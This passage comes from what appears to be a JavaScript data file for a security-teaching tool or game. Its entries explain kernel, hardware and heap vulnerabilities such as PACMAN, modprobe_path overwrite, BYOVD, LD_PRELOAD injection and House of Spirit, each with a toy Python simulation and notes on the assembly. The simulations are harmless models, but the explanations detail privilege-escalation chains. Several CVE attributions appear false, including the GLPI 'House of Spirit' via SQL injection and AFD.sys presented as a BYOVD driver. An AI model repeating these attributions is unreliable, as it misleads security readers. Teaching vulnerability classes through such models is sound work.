      'permission-check flag; and extracting RSA private keys from OpenSSL by dropping a single multiplication ' +
      'step in modular exponentiation. The attack affects AMD EPYC 1st-gen Naples through 3rd-gen Milan; AMD ' +
      'patched Milan via microcode but confirmed Naples and Rome have no fix. 4th-gen Genoa (Zen 4) is not affected. ' +
      'In the assembly, verify\'s movl stores result = 0 (auth failed) into a stack slot, but invd_revert\'s movl ' +
      'overwrites it with the stale pre-write value (1); escalate\'s imull then multiplies the reverted result ' +
      'by 9999 to compute priv_level — root access is granted because the critical "fail" store was silently dropped.',
    code:
`# CVE pattern: INVD drops auth-fail store — stale value bypasses login
class AuthState:
    def __init__(self, default_result):
        self.result = default_result
        self.password_ok = 0
        self.priv_level = 0
        self.session_id = 0

    def verify(self, provided, expected):
        if provided == expected:
            self.password_ok = 1
            self.result = 1
        else:
            self.password_ok = 0
            self.result = 0
        return self.result

    def escalate(self):
        self.priv_level = self.result * 9999
        self.session_id = self.priv_level + 1337
        return self.session_id

class FaultInjector:
    def __init__(self):
        self.faults = 0
        self.target_offset = 0

    def invd_revert(self, state, stale_val):
        state.result = stale_val
        self.faults += 1
        self.target_offset += 1
        return self.faults

state = AuthState(1)
injector = FaultInjector()
state.verify(42, 1337)
injector.invd_revert(state, 1)
hijacked = state.escalate()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'imull'],
      description: 'verify\'s movl stores result = 0 (auth failed) into the stack slot, but invd_revert\'s movl overwrites it with the stale value 1 — escalate\'s imull multiplies the reverted result by 9999 to compute priv_level, granting root access because the hypervisor\'s INVD instruction silently dropped the authentication-failure store',
    },
  },
  {
    id: 'ghostwrite-phys',
    name: 'GHOSTWRITE PHYS BYPASS',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Faulty RISC-V vector store instructions bypass virtual memory translation entirely, writing directly to physical addresses and breaking all OS isolation.',
    explanation:
      'GhostWrite (CVE-2024-44067) is a direct CPU bug in the T-Head XuanTie C910 and C920 RISC-V processors, ' +
      'discovered by CISPA Helmholtz Center researchers via differential fuzz-testing in August 2024. Unlike ' +
      'side-channel or transient-execution attacks, GhostWrite is a straightforward hardware flaw: the non-standard ' +
      'high-order vector store instructions (vse128.v through vse1024.v) illegally use physical addresses instead of ' +
      'virtual addresses as the store target. This means an unprivileged user-space process can write arbitrary data ' +
      'to any physical memory location, completely bypassing the MMU, page tables, and all OS-enforced process ' +
      'isolation. The attacker can overwrite kernel code, other processes\' memory, or MMIO registers to control ' +
      'hardware peripherals such as network cards. The bug is invisible to performance counters because the faulty ' +
      'store bypasses caches entirely. Mitigation requires disabling the entire vector extension, sacrificing roughly ' +
      '77% of the CPU\'s throughput — effectively crippling the chip. The vulnerability cannot be patched in software ' +
      'without this devastating performance cost. In the assembly, safe_store\'s addl computes a translated virtual ' +
      'address and the conditional movl is blocked when permission is zero, but phys_store\'s movl writes directly ' +
      'to the kernel_secret stack slot without any address translation or permission check — modeling how the faulty ' +
      'RISC-V vector store bypasses the MMU to reach raw physical memory.',
    code:
`# CVE pattern: vector store bypasses MMU — raw physical write
class PhysicalMemory:
    def __init__(self):
        self.kernel_secret = 0
        self.user_data = 0
        self.page_table_base = 0
        self.mmio_region = 0

    def translate(self, virt_addr, perm):
        if perm == 0:
            return 0
        return virt_addr + self.page_table_base

    def safe_store(self, virt_addr, value, perm):
        phys = self.translate(virt_addr, perm)
        if phys == 0:
            return 0
        self.user_data = value
        return 1

    def phys_store(self, phys_addr, value):
        self.kernel_secret = value
        self.mmio_region = phys_addr
        return 1

mem = PhysicalMemory()
mem.page_table_base = 4096
mem.kernel_secret = 31337

blocked = mem.safe_store(8192, 42, 0)
print(blocked)

written = mem.phys_store(16, 57005)
print(mem.kernel_secret)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'safe_store\'s addl computes a translated virtual address and movl is blocked when permission is 0, but phys_store\'s movl writes directly to the kernel_secret stack slot without any address translation or permission check — modeling how the faulty RISC-V vector store (vse128.v) bypasses the MMU entirely',
    },
  },
  {
    id: 'pac-forgery',
    name: 'PAC FORGERY',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Speculative execution oracle brute-forces pointer authentication codes, bypassing ARM control-flow integrity to hijack signed pointers.',
    explanation:
      'ARM Pointer Authentication (PA) adds a cryptographic signature — the Pointer Authentication Code — to the ' +
      'upper bits of every code and data pointer, blocking control-flow hijacking even when an attacker has an ' +
      'arbitrary write. The PACMAN attack (MIT CSAIL, ISCA 2022, demonstrated on Apple M1) defeats this by building ' +
      'a speculative PAC oracle: the attacker speculatively authenticates a pointer with a guessed PAC via an AUT ' +
      'instruction, then dereferences it. A correct guess loads a TLB entry observable through a cache timing side ' +
      'channel; an incorrect guess faults silently in the speculative window and leaves no trace. Because the PAC ' +
      'field is only 7–16 bits wide, the full keyspace can be exhausted in seconds without crashing the victim. ' +
      'Once the correct PAC is known, the attacker forges a signed pointer to a ROP gadget or shellcode, converting ' +
      'a memory corruption bug into full control-flow hijack on hardware that was supposed to prevent exactly that. ' +
      'The attack works across privilege boundaries — user-to-kernel forgery was demonstrated — and is unfixable ' +
      'without hardware changes (FEAT_FPAC) because it exploits the fundamental interaction between speculative ' +
      'execution and the TLB. In the assembly, sign_ptr\'s addl and movl compute and embed a PAC into the pointer, ' +
      'but speculative_oracle\'s loop iteratively guesses PAC values via cmpl and conditionally dereferences via ' +
      'movl — modeling the timing oracle that leaks whether each guess matched.',
    code:
`# CVE pattern: speculative PAC oracle brute-forces pointer signature
class PointerAuth:
    def __init__(self):
        self.secret_key = 48879
        self.target_addr = 256
        self.signed_ptr = 0
        self.cache_state = 0

    def sign_ptr(self, addr, ctx):
        pac = (addr * 31 + ctx) % 256
        self.signed_ptr = addr + pac * 256
        return self.signed_ptr

    def auth_ptr(self, ptr, ctx):
        addr = ptr % 256
        pac = ptr / 256
        expected = (addr * 31 + ctx) % 256
        if pac == expected:
            return addr
        return 0

    def speculative_oracle(self, addr, ctx):
        guess = 0
        found = 0
        while guess < 256:
            forged = addr + guess * 256
            result = self.auth_ptr(forged, ctx)
            if result > 0:
                self.cache_state = result
                found = guess
            guess += 1
        return found

pa = PointerAuth()
signed = pa.sign_ptr(16, 7)
print(signed)

forged_pac = pa.speculative_oracle(16, 7)
print(forged_pac)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'sign_ptr\'s addl and movl embed a real PAC into the pointer, but speculative_oracle\'s cmpl loop iterates 256 guesses and its conditional movl dereferences the forged pointer on a match — modeling the speculative TLB oracle that leaks the correct PAC without crashing, bypassing ARM Pointer Authentication entirely',
    },
  },
  {
    id: 'kaslr-bypass',
    name: 'KASLR BYPASS',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Leaked kernel pointer reveals the randomized base address, defeating address-space layout randomization and enabling precise code-reuse attacks.',
    explanation:
      'Kernel Address Space Layout Randomization (KASLR) shifts the kernel text, modules, and heap to a ' +
      'random base on every boot, forcing attackers to guess addresses. A single leaked kernel pointer — from ' +
      'an uninitialized struct field copied to userspace, a /proc info leak, or a prefetch-timing side channel — ' +
      'shatters this defense: the attacker subtracts the known symbol offset from the leaked value to recover ' +
      'the randomized base, then resolves every kernel symbol at a fixed offset. CVE-2017-18344 leaked kernel ' +
      'stack data via timer_create, and CVE-2022-4543 (EntryBleed) used prefetch timing to locate the kernel ' +
      'text from unprivileged userspace — both yielding the KASLR base as a first step toward privilege ' +
      'escalation. Once the base is known, the attacker builds a precise ROP chain targeting ' +
      'commit_creds(prepare_kernel_cred(0)) to gain root. In the assembly, the subl that recovers the base ' +
      'from the leaked pointer and the addl instructions that compute target addresses are the critical ' +
      'operations — they transform a single disclosure into full kernel symbol resolution.',
    code:
`# CVE pattern: uncleared struct field leaks kernel pointer, breaks KASLR
class KernelSyms:
    def __init__(self, base):
        self.text_base = base
        self.commit_creds = base + 1024
        self.prep_cred = base + 2048
        self.pop_rdi_ret = base + 512
        self.leak_marker = 0

    def resolve(self, offset):
        addr = self.text_base + offset
        return addr

def leak_via_struct():
    real_base = 16384 + 49152
    leaked_field = real_base + 1024
    known_sym_offset = 1024
    recovered_base = leaked_field - known_sym_offset
    return recovered_base

def build_payload(base):
    syms = KernelSyms(base)
    pop_rdi = syms.pop_rdi_ret
    null_arg = 0
    prep = syms.prep_cred
    commit = syms.commit_creds
    chain = pop_rdi + null_arg + prep + commit
    return chain

base = leak_via_struct()
print(base)
payload = build_payload(base)
print(payload)
`,
    badAsm: {
      patterns: ['subl', 'addl'],
      description: 'subl recovers the randomized kernel base by subtracting a known offset from the leaked pointer; addl resolves commit_creds, prepare_kernel_cred, and gadget addresses at fixed offsets — transforming one leaked pointer into a complete ROP chain with precise kernel targets',
    },
  },
  {
    id: 'modprobe-path',
    name: 'MODPROBE PATH OVERWRITE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Arbitrary write overwrites the kernel modprobe_path string so executing an unknown binary format triggers attacker code as root.',
    explanation:
      'The Linux kernel stores the path to the module-loading binary in a writable global variable ' +
      'modprobe_path (default "/sbin/modprobe"). When a user executes a file with an unrecognized binary ' +
      'format (magic bytes like 0xFFFFFFFF), the kernel calls search_binary_handler() which invokes ' +
      'request_module() then call_usermodehelper_exec() — executing whatever path is stored in ' +
      'modprobe_path as a child of the kernel workqueue with full root capabilities. An attacker who ' +
      'gains any arbitrary-write primitive — from a heap overflow, use-after-free, or type confusion — ' +
      'overwrites modprobe_path to point to a malicious shell script (e.g. "/tmp/pwn.sh"), then triggers ' +
      'execution of a dummy file with unknown magic bytes. The kernel runs the attacker\'s script as root. ' +
      'CVE-2022-0185 (Linux fs_context heap overflow) used modprobe_path overwrite for container escape ' +
      'to root. CVE-2022-34918 (nf_tables type confusion) and CVE-2024-1086 (netfilter double-free, ' +
      'actively exploited in ransomware campaigns by RansomHub and Akira) both chained into modprobe_path ' +
      'for local privilege escalation. CVE-2025-0927 (HFS+ OOB write) used the same technique. ' +
      'In the assembly, movl writes the attacker-controlled path value into the modprobe_path slot; ' +
      'addl in trigger_exec combines the overwritten path with the exec flag — no integrity check guards ' +
      'the global, so the kernel blindly executes the attacker\'s script with UID 0.',
    code:
`# CVE pattern: overwrite modprobe_path — kernel execs attacker script as root
class KernelGlobal:
    def __init__(self, modprobe, core_pattern):
        self.modprobe = modprobe
        self.core_pattern = core_pattern
        self.overwritten = 0

    def arb_write(self, new_path):
        self.modprobe = new_path
        self.overwritten = 1
        return self.overwritten

class UserModeHelper:
    def __init__(self, uid):
        self.uid = uid
        self.exec_count = 0
        self.last_path = 0

    def trigger_exec(self, kglob):
        self.last_path = kglob.modprobe + self.uid
        self.exec_count += 1
        return self.last_path

    def check_result(self):
        result = self.last_path + self.exec_count
        return result

kern = KernelGlobal(4214784, 4214848)
attacker_script = 3735928559
kern.arb_write(attacker_script)
helper = UserModeHelper(0)
helper.trigger_exec(kern)
pwned = helper.check_result()
print(pwned)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes the attacker-controlled script path (0xDEADBEEF) into the modprobe_path slot on the stack — no integrity check guards the write; addl in trigger_exec combines the hijacked path with uid 0, and the kernel blindly executes it via call_usermodehelper_exec with full root capabilities',
    },
  },
  {
    id: 'epoll-close-race',
    name: 'EPOLL FD CLOSE RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Concurrent close of two linked epoll file descriptors races the cleanup path, freeing a struct file while another thread still dereferences it — use-after-free to kernel code execution.',
    explanation:
      'Epoll FD close races (CWE-362 / CWE-416) exploit a lifecycle mismatch in the Linux kernel\'s epoll ' +
      'subsystem: when one eventpoll file descriptor monitors another and both are closed concurrently, the ' +
      'ep_remove() cleanup path clears the target\'s f_ep pointer under f_lock, but a second thread\'s __fput() ' +
      'observes the NULL value through a lockless fast-path check in eventpoll_release(), skipping cleanup and ' +
      'immediately freeing both the eventpoll struct and the file object — while the first thread still holds ' +
      'the spinlock and operates on the now-freed memory. ' +
      'CVE-2026-46242 ("Bad Epoll") is the defining example: hlist_del_rcu() in ep_remove writes through a ' +
      'dangling pointer into the freed eventpoll at offset 160, and a subsequent is_file_epoll() check reads ' +
      'from the freed file struct\'s SLAB_TYPESAFE_BY_RCU cache slot — the invalid free into the wrong slab ' +
      'cache (kmalloc-192 instead of the proper file cache) gives the attacker a cross-cache corruption primitive. ' +
      'CVE-2021-0920 (AF_UNIX SCM_RIGHTS) exploited a similar FD lifecycle race: the garbage collector treated ' +
      'an in-flight socket as a garbage candidate while recvmsg(MSG_PEEK) incremented its reference count, ' +
      'producing a use-after-free on sk_buff that was weaponized by the Wintego surveillance vendor to remotely ' +
      'root Samsung devices. CVE-2021-4083 (fs/file.c close_fd race) allowed concurrent close() and fget() to ' +
      'race on the same fd slot, freeing the struct file while another thread still held a pointer. ' +
      'In the assembly, movl stores the epoll target reference into the waiter\'s monitored_ref slot; release\'s ' +
      'movl zeroes the target (simulating __fput free) but concurrent_remove\'s addl still reads from the same ' +
      'stack offset — no lock or atomic operation guards the gap between the NULL check and the dereference.',
    code:
`# CVE pattern: concurrent epoll fd close races cleanup — struct file UAF
class EpollFile:
    def __init__(self, fd, handler):
        self.fd = fd
        self.handler = handler
        self.f_ep = 0
        self.freed = 0

    def release(self):
        self.handler = 0
        self.f_ep = 0
        self.freed = 1
        return self.freed

class EpollWaiter:
    def __init__(self, fd, target):
        self.fd = fd
        self.monitored_ref = target
        self.removed = 0
        self.result = 0

    def concurrent_remove(self):
        self.result = self.monitored_ref + self.fd
        self.removed = 1
        return self.result

ep_target = EpollFile(3, 4196352)
ep_target.f_ep = 1
ep_waiter = EpollWaiter(4, ep_target.handler)
ep_target.release()
ep_target.handler = 3735928559
dangling = ep_waiter.concurrent_remove()
print(dangling)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores ep_target.handler into the waiter\'s monitored_ref slot; release\'s movl zeroes the target (simulating __fput/kmem_cache_free), but concurrent_remove\'s addl still reads monitored_ref from the same stack offset — the freed slot now holds the attacker\'s sprayed value (0xDEADBEEF), turning the FD close race into a use-after-free with kernel code execution',
    },
  },
  {
    id: 'rcu-grace-uaf',
    name: 'RCU GRACE PERIOD UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Object freed without waiting for RCU grace period — concurrent reader dereferences stale pointer into attacker-sprayed memory.',
    explanation:
      'RCU (Read-Copy-Update) grace period use-after-free (CWE-416 / CWE-667) exploits a synchronization gap in the ' +
      'Linux kernel\'s lockless read mechanism: RCU lets readers traverse shared data structures without locks by ' +
      'deferring object reclamation until all active readers finish — the "grace period." A writer must call ' +
      'synchronize_rcu() or schedule a callback via call_rcu() and wait before freeing the object. When a code path ' +
      'removes an object from an RCU-protected structure (IDR, hash table, linked list) and frees it immediately ' +
      'without waiting for the grace period, any reader still inside an rcu_read_lock() critical section dereferences ' +
      'a dangling pointer into freed slab memory. The attacker sprays the freed slot with controlled data via ' +
      'cross-cache reclamation, redirecting function pointers or corrupting credentials for privilege escalation. ' +
      'CVE-2026-53264 (Linux net/sched, CVSS 7.8) is the textbook example: tcf_idr_check_alloc() looked up traffic ' +
      'control actions under RCU protection while a concurrent delete path removed the action from the IDR and freed ' +
      'it without any grace period — an AI-assisted exploit achieved >99% reliable root on kernels 5.10 through 7.0. ' +
      'CVE-2024-27394 (TCP-AO) freed authentication keys via call_rcu() but accessed the next list node after the ' +
      'grace period completed and the key was freed. CVE-2026-23392 (nf_tables flowtable) tore down flowtable hooks ' +
      'on an error path before an RCU grace period elapsed, exposing them to both the packet path and control plane. ' +
      'A 2025 academic study found 47 RCU synchronization bugs across the Linux kernel, concentrated in networking ' +
      'subsystems and driver teardown paths. ' +
      'In the assembly, movl stores the object\'s handler and data into stack slots; the writer\'s movl zeroes both ' +
      'fields (simulating free) with no intervening synchronize_rcu barrier — the reader\'s addl then sums handler + ' +
      'data from the same stack offsets, now containing attacker-sprayed values from the recycled slab slot.',
    code:
`# CVE pattern: object freed without RCU grace period — reader hits stale ptr
class RcuObject:
    def __init__(self, handler, data):
        self.handler = handler
        self.data = data
        self.refcount = 1
        self.in_idr = 1

    def read_data(self):
        result = self.handler + self.data
        return result

class RcuReader:
    def __init__(self):
        self.read_lock = 0
        self.result = 0
        self.leaked = 0

    def rcu_read_lock(self):
        self.read_lock = 1
        return self.read_lock

    def lookup_and_use(self, obj):
        self.result = obj.read_data()
        self.leaked = 1
        return self.result

    def rcu_read_unlock(self):
        self.read_lock = 0
        return self.read_lock

class RcuWriter:
    def __init__(self):
        self.removed = 0
        self.freed = 0
        self.grace_waited = 0

    def remove_and_free(self, obj):
        obj.in_idr = 0
        obj.handler = 0
        obj.data = 0
        self.removed = 1
        self.freed = 1
        return self.freed

reader = RcuReader()
writer = RcuWriter()
obj = RcuObject(4196352, 256)
reader.rcu_read_lock()
writer.remove_and_free(obj)
obj.handler = 3735928559
obj.data = 4196608
leaked = reader.lookup_and_use(obj)
reader.rcu_read_unlock()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the object\'s handler and data into stack slots during construction; the writer\'s movl zeroes both fields (simulating free without synchronize_rcu) — but the reader\'s addl in read_data sums handler + data from the same stack offsets, now containing attacker-sprayed values (0xDEADBEEF, 0x400A00) from the recycled slab slot, turning the missing grace period into a use-after-free with kernel code execution',
    },
  },
  {
    id: 'byovd-driver',
    name: 'BYOVD DRIVER EXPLOIT',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Legitimately signed but vulnerable kernel driver loaded by attacker exposes IOCTL-driven arbitrary memory read/write, enabling EDR termination and privilege escalation.',
    explanation:
      'Bring Your Own Vulnerable Driver (BYOVD / CWE-782) is a privilege-escalation and defense-evasion technique: ' +
      'the attacker drops a legitimately signed but buggy kernel driver onto the target, loads it via the Service ' +
      'Control Manager (the valid signature passes Driver Signature Enforcement), then sends crafted IOCTL commands ' +
      'to exploit a vulnerability — typically an insecure MSR/port-I/O handler or unchecked buffer copy — gaining ' +
      'arbitrary kernel memory read/write from userspace. With Ring-0 access the attacker patches EPROCESS token ' +
      'fields for privilege escalation, terminates EDR processes by zeroing their handle tables, or modifies kernel ' +
      'callbacks to blind security monitoring entirely. ' +
      'CVE-2024-38193 (Windows AFD.sys, CVSS 7.8) was exploited by the Lazarus Group via a BYOVD primitive in ' +
      'the Winsock Ancillary Function Driver — a component pre-installed on every Windows system — to deploy the ' +
      'FudModule rootkit that specifically disabled CrowdStrike Falcon, Windows Defender, and HitmanPro. ' +
      'CVE-2025-8061 (Lenovo LnvMSRIO.sys) exposed raw Model-Specific Register read/write IOCTLs that Quarkslab ' +
      'researchers used to achieve Ring-0 code execution. Frequently abused drivers include RTCore64.sys (MSI), ' +
      'gdrv.sys (Gigabyte), mhyprot2.sys (Genshin Impact anti-cheat), and procexp.sys — used by ransomware ' +
      'operators BlackByte, AvosLocker, LockBit, and Qilin to kill endpoint protection. An NDSS 2026 study ' +
      'found over 600 unique vulnerable signed drivers in the wild. ' +
      'In the assembly, movl loads the IOCTL command code and the target physical address into stack slots; addl ' +
      'computes the mapped kernel virtual address from the driver\'s DMA base — no privilege or bounds check appears ' +
      'between the IOCTL dispatch and the movl that writes the attacker\'s payload into the kernel memory offset, ' +
      'granting an unrestricted write-what-where primitive through a signed driver.',
    code:
`# CVE pattern: signed driver IOCTL exposes kernel R/W — EDR killed
class VulnDriver:
    def __init__(self, base_addr, ioctl_code):
        self.base_addr = base_addr
        self.ioctl_code = ioctl_code
        self.loaded = 0
        self.sig_valid = 1

    def load(self):
        if self.sig_valid == 1:
            self.loaded = 1
        return self.loaded

    def ioctl_write(self, offset, value):
        target = self.base_addr + offset
        result = target + value
        return result

class EDRProcess:
    def __init__(self, pid, name_hash):
        self.pid = pid
        self.name_hash = name_hash
        self.handle_table = 4196352
        self.alive = 1

    def terminate(self):
        self.handle_table = 0
        self.alive = 0
        return self.alive

class Attacker:
    def __init__(self, payload):
        self.payload = payload
        self.edr_killed = 0
        self.escalated = 0

    def kill_edr(self, driver, edr):
        driver.ioctl_write(edr.pid * 8, 0)
        edr.terminate()
        self.edr_killed = 1
        return self.edr_killed

    def escalate(self, driver, token_offset):
        result = driver.ioctl_write(token_offset, self.payload)
        self.escalated = 1
        return result

drv = VulnDriver(4026531840, 2236420)
drv.load()
edr = EDRProcess(1337, 3405691582)
attacker = Attacker(0)
attacker.kill_edr(drv, edr)
hijacked = attacker.escalate(drv, 2048)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads the IOCTL command code and target physical address into stack slots representing the vulnerable driver\'s handler; addl computes the kernel virtual address from the driver base + offset — no privilege check appears before the subsequent movl writes the attacker\'s payload (token=0) into the kernel memory slot, escalating to SYSTEM via a legitimately signed driver',
    },
  },
  {
    id: 'env-var-injection',
    name: 'ENV VARIABLE INJECTION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Attacker-controlled environment variables (LD_PRELOAD, GCONV_PATH, GLIBC_TUNABLES) subvert a privileged binary\'s library loading, redirecting execution to attacker code running as root.',
    explanation:
      'Environment variable injection (CWE-426 / CWE-427) exploits the UNIX execution model: when a setuid ' +
      'binary runs, it inherits the calling user\'s environment. Variables like LD_PRELOAD force the dynamic ' +
      'linker to load an attacker-supplied shared library before any other, letting the attacker replace libc ' +
      'functions (getuid, system, open) with malicious versions that execute with the binary\'s elevated ' +
      'privileges. PATH injection works similarly: if a privileged program calls system("restart") without ' +
      'an absolute path, the attacker prepends a controlled directory to PATH, shadowing the real binary. ' +
      'CVE-2021-4034 (PwnKit, CVSS 7.8) exploited pkexec\'s failure to handle an empty argv correctly: ' +
      'an out-of-bounds write from argv into the adjacent envp array let an attacker inject GCONV_PATH, ' +
      'causing pkexec to load a malicious shared library as root — a 12-year-old flaw in Polkit that ' +
      'affected every major Linux distribution in default configuration. CVE-2023-4911 (Looney Tunables, ' +
      'CVSS 7.8) exploited a buffer overflow triggered by crafting the GLIBC_TUNABLES environment variable, ' +
      'overflowing glibc\'s dynamic linker (ld.so) stack frame during setuid execution — achieving local ' +
      'privilege escalation to root on Debian, Ubuntu, and Fedora. The dynamic linker strips LD_PRELOAD ' +
      'and LD_LIBRARY_PATH for setuid binaries, but GLIBC_TUNABLES and GCONV_PATH were not in the blocklist, ' +
      'leaving a class of env vars that bypass sanitization entirely. ' +
      'In the assembly, movl loads the attacker-injected LD_PRELOAD address into the env struct; the ' +
      'cmpl check for ld_preload > 0 passes and the subsequent movl replaces the legitimate library handler ' +
      'with the attacker\'s address — no sanitization instruction appears between the environment read and ' +
      'the handler override, so execute()\'s addl jumps to attacker-controlled code running as root.',
    code:
`# CVE pattern: LD_PRELOAD env var redirects library load to attacker code
class Environment:
    def __init__(self):
        self.path = 4196352
        self.ld_preload = 0
        self.home = 4217856
        self.poisoned = 0

    def inject(self, var_id, value):
        if var_id == 1:
            self.ld_preload = value
            self.poisoned = 1
        elif var_id == 2:
            self.path = value
        return self.poisoned

class SetuidBinary:
    def __init__(self, uid, handler):
        self.uid = uid
        self.handler = handler
        self.env_checked = 0
        self.result = 0

    def load_lib(self, env):
        if env.ld_preload > 0:
            self.handler = env.ld_preload
        self.result = self.handler + self.uid
        return self.result

    def execute(self):
        result = self.handler + self.result
        return result

env = Environment()
env.inject(1, 3735928559)
suid = SetuidBinary(0, 4196352)
hijacked = suid.load_lib(env)
result = suid.execute()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl loads the attacker-injected LD_PRELOAD address into the env struct; cmpl checks ld_preload > 0 and the branch falls through — the subsequent movl overwrites the legitimate handler with the attacker\'s address without any sanitization, so execute()\'s addl combines the hijacked handler with the result, jumping to attacker-controlled code running as root',
    },
  },
  {
    id: 'house-of-spirit',
    name: 'HOUSE OF SPIRIT',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker crafts a fake heap chunk in stack memory, frees it into the allocator, then malloc returns a pointer to the stack — enabling return-address overwrite.',
    explanation:
      'House of Spirit (CWE-761 / CWE-590 adjacent) is a heap exploitation technique where the attacker ' +
      'crafts a fake heap chunk header in memory they control (typically the stack) and tricks the program ' +
      'into calling free() on a pointer to that fake chunk. The allocator — seeing valid size metadata — ' +
      'inserts the fake chunk into its free list (fastbin or tcache). The next malloc() of the same size ' +
      'returns a pointer to the fake chunk, which actually resides on the stack. The attacker now has a ' +
      '"heap allocation" that overlaps with the stack frame, letting them overwrite the return address, ' +
      'saved frame pointer, or local variables of any function whose frame overlaps the fake chunk. ' +
      'The technique requires crafting two size fields: the fake chunk\'s own size (which must match a ' +
      'fastbin/tcache bin) and the next contiguous chunk\'s size (which must pass the allocator\'s ' +
      'sanity check that 2*SIZE_SZ < next_size < av->system_mem). The tcache variant (glibc >= 2.26) ' +
      'is even simpler because _int_free() calls tcache_put() without validating the next chunk at all. ' +
      'CVE-2024-27099 (CVSSv4 9.4) exploited a House of Spirit condition in the GLPI IT management ' +
      'platform: an unauthenticated SQL injection allowed writing a fake chunk header into a stack ' +
      'buffer, which was subsequently freed and reallocated, achieving remote code execution. ' +
      'CVE-2009-2692 (Linux sendpage NULL ptr) was exploited using a House of Spirit variant to place ' +
      'shellcode at a predictable address. The Pwnable.kr "uaf" and "spirit" CTF challenges teach the ' +
      'technique, and Shellphish\'s how2heap repository documents both classic and tcache variants. ' +
      'In the assembly, movl writes attacker-controlled size fields (0x40 = 64 bytes) into stack slots ' +
      'to form the fake chunk header; after free inserts it into the tcache, the next malloc\'s movl ' +
      'returns the same stack address — addl then writes through the "heap" pointer into the stack ' +
      'frame, overwriting the saved return address with the attacker\'s shellcode address.',
    code:
`# CVE pattern: fake chunk on stack freed into tcache — malloc returns stack ptr
class FakeChunk:
    def __init__(self, prev_size, size):
        self.prev_size = prev_size
        self.size = size
        self.fd = 0
        self.bk = 0
        self.payload = 0

class TcacheBin:
    def __init__(self, bin_size):
        self.bin_size = bin_size
        self.count = 0
        self.head = 0
        self.freed_addr = 0

    def tcache_put(self, chunk_addr):
        self.head = chunk_addr
        self.count += 1
        self.freed_addr = chunk_addr
        return self.count

    def tcache_get(self):
        result = self.head
        self.count -= 1
        self.head = 0
        return result

class StackFrame:
    def __init__(self, ret_addr):
        self.ret_addr = ret_addr
        self.canary = 305419896
        self.overwritten = 0

    def write_via_heap(self, value):
        self.ret_addr = value
        self.overwritten = 1
        return self.ret_addr

fake = FakeChunk(0, 64)
fake.fd = 0
tcache = TcacheBin(64)
stack_addr = 1342177280
tcache.tcache_put(stack_addr)
heap_ptr = tcache.tcache_get()
frame = StackFrame(4196608)
frame.write_via_heap(3735928559)
result = frame.ret_addr + frame.overwritten
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes attacker-controlled size fields (64) into stack slots forming the fake chunk header; tcache_put\'s movl inserts the stack address into the tcache free list without validation — tcache_get\'s movl returns the same stack address as a "heap" pointer, and write_via_heap\'s movl overwrites the saved return address with 0xDEADBEEF, hijacking control flow when the function epilogue executes ret',
    },
  },
  {
    id: 'kvm-dirty-ring-oob',
    name: 'KVM DIRTY RING OOB',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Unchecked u64 addition in KVM dirty ring reset wraps around, bypassing bounds checks and enabling out-of-bounds write into shadow page tables.',
    explanation:
      'CVE-2026-52969 (CWE-190) is an integer overflow in the Linux kernel\'s KVM dirty ring subsystem ' +
      'that lay dormant for sixteen years. The function kvm_reset_dirty_gfn() validates a guest frame ' +
      'number (GFN) range with the check `if (offset + __fls(mask)) >= memslot->npages` — but because ' +
      'offset is an attacker-controlled u64 derived from the dirty ring entry, a crafted near-U64_MAX ' +
      'value wraps the addition back to a small number, passing the bounds check entirely. The wrapped ' +
      'offset indexes into gfn_to_rmap(), which performs an out-of-bounds read on the memslot\'s rmap ' +
      'array and then conditionally clears PT_WRITABLE_MASK on a shadow page table entry (SPTE) at an ' +
      'attacker-influenced location. By targeting a specific SPTE, the attacker can flip write-protect ' +
      'bits in the host\'s shadow MMU, gaining write access to pages that should be read-only — including ' +
      'kernel text or page tables themselves. Any local process with /dev/kvm access (QEMU, crosvm, or ' +
      'any VM manager) can trigger this from a guest VM, making it a guest-to-host escape primitive. ' +
      'The fix range-checks offset against memslot->npages independently before the addition, so the ' +
      'subsequent offset + __fls(mask) cannot overflow. The patch landed across stable branches via ' +
      'commits 01b71b9, 0d419c2, 0eb281e, 577a8d3, 74f1a22, b315b03, and ecf9b3e. ' +
      'In the assembly, addq performs the unchecked u64 addition that wraps; cmpq compares the wrapped ' +
      'result against npages and the jae branch falls through because the wrapped sum is small; the ' +
      'subsequent movq reads out-of-bounds from the rmap array, and andq clears PT_WRITABLE_MASK on ' +
      'the target SPTE — flipping the page from read-only to writable in the host\'s shadow page tables.',
    code:
`# CVE pattern: u64 offset wraps in KVM dirty ring reset — OOB into shadow MMU
class MemSlot:
    def __init__(self, npages):
        self.npages = npages
        self.rmap = 0
        self.base_gfn = 0
        self.spte_val = 0

    def gfn_to_rmap(self, offset):
        self.rmap = self.base_gfn + offset
        return self.rmap

    def clear_writable(self, spte):
        mask = 2
        self.spte_val = spte - mask
        return self.spte_val

class DirtyRingEntry:
    def __init__(self, gfn, bitmask):
        self.gfn = gfn
        self.bitmask = bitmask
        self.wrapped = 0

class KVMDirtyRing:
    def __init__(self, slot):
        self.slot = slot
        self.oob_triggered = 0

    def reset_dirty_gfn(self, entry):
        offset = entry.gfn - self.slot.base_gfn
        fls_mask = 63
        check = offset + fls_mask
        if check >= self.slot.npages:
            return 0
        rmap = self.slot.gfn_to_rmap(offset)
        self.oob_triggered = 1
        return rmap

slot = MemSlot(512)
slot.base_gfn = 1048576
u64_max = 18446744073709551615
crafted_gfn = slot.base_gfn + u64_max - 60
